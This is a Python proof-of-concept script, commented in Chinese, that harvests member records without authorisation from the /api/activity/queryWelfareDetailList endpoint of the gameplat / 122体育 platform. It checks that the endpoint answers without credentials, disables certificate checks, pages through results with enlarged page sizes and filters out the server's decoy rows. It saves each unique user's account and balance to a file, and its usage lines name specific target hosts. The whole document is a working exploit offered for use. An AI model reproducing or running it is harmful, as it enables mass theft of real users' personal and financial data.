#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
gameplat / 122体育 /api/activity/queryWelfareDetailList 未授权会员明细收割
- 无任何凭据
- current/size 分页放大，userId 去重
- 自动剔除服务端在深翻后返回的合成假数据（id == null）
用法:
    python poc_query_welfare_enum.py https://usjz1203.1220029.com
    python poc_query_welfare_enum.py https://qs2345.qs5050.com:51668 --max-page 500 --size 200
依赖: requests
注意: 本机有 HTTP 代理时脚本已显式禁用环境代理；如需走代理自行改 proxies。
"""
import sys, json, time, argparse
import requests

PATH = "/api/activity/queryWelfareDetailList"
UA = "Mozilla/5.0"


def probe(base, max_page=5, size=100, sleep=1.0, out="welfare_users.jsonl"):
    s = requests.Session()
    s.trust_env = False          # 忽略 HTTP(S)_PROXY
    s.verify = False
    hdr = {"User-Agent": UA}

    # 1) 匿名单发定性
    r = s.get(base.rstrip("/") + PATH, headers=hdr, timeout=20)
    print(f"[*] {PATH} -> HTTP {r.status_code}, {len(r.content)}B")
    if r.status_code != 200:
        print("[!] 非 200，换端口/换镜像或确认目标是否该框架")
        return
    try:
        j = r.json()
    except Exception:
        print("[!] 响应不是 JSON（可能是代理页/SPA 首页）")
        return
    data = j.get("data") or []
    print(f"[*] code={j.get('code')} message={j.get('message')} first_page={len(data)}")
    if not data:
        print("[!] data 为空：换 activityId 或确认该租户无发放记录")
        return
    print("[*] 样例:", json.dumps(data[0], ensure_ascii=False)[:300])

    # 2) 三态对照（可选，仅打印体积）
    for name, h in (("token", {"Authorization": "Bearer <REDACTED>"}),
                    ("empty", {"Authorization": "Bearer"})):
        hh = dict(hdr); hh.update(h)
        rr = s.get(base.rstrip("/") + PATH, headers=hh, timeout=20)
        print(f"[*] {name}: HTTP {rr.status_code} {len(rr.content)}B (应与匿名一致)")

    # 3) 分页收割
    users, seen, pages_real = {}, set(), 0
    with open(out, "w", encoding="utf-8") as f:
        for page in range(1, max_page + 1):
            url = f"{base.rstrip('/')}{PATH}?current={page}&size={size}"
            rr = s.get(url, headers=hdr, timeout=30)
            if rr.status_code != 200:
                print(f"[!] page {page} HTTP {rr.status_code}，停止")
                break
            rows = (rr.json().get("data") or [])
            real = [x for x in rows if x.get("id") is not None]
            if not real:
                print(f"[*] page {page}: 全为合成假数据(id=null)，截断")
                break
            pages_real += 1
            for x in real:
                uid = x.get("userId")
                if uid is None or uid in seen:
                    continue
                seen.add(uid)
                users[uid] = x
                f.write(json.dumps(x, ensure_ascii=False) + "\n")
            print(f"[*] page {page}: got {len(rows)} rows, real={len(real)}, unique_users={len(users)}")
            time.sleep(sleep)

    print(f"[+] 完成: 真实页数={pages_real} 唯一 userId={len(users)} 落盘={out}")
    if users:
        uid = next(iter(users))
        print(f"[+] 样例 userId={uid} account={users[uid].get('account')} money={users[uid].get('money')}")


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("base")
    ap.add_argument("--max-page", type=int, default=5)
    ap.add_argument("--size", type=int, default=100)
    ap.add_argument("--sleep", type=float, default=1.0)
    ap.add_argument("--out", default="welfare_users.jsonl")
    a = ap.parse_args()
    probe(a.base, a.max_page, a.size, a.sleep, a.out)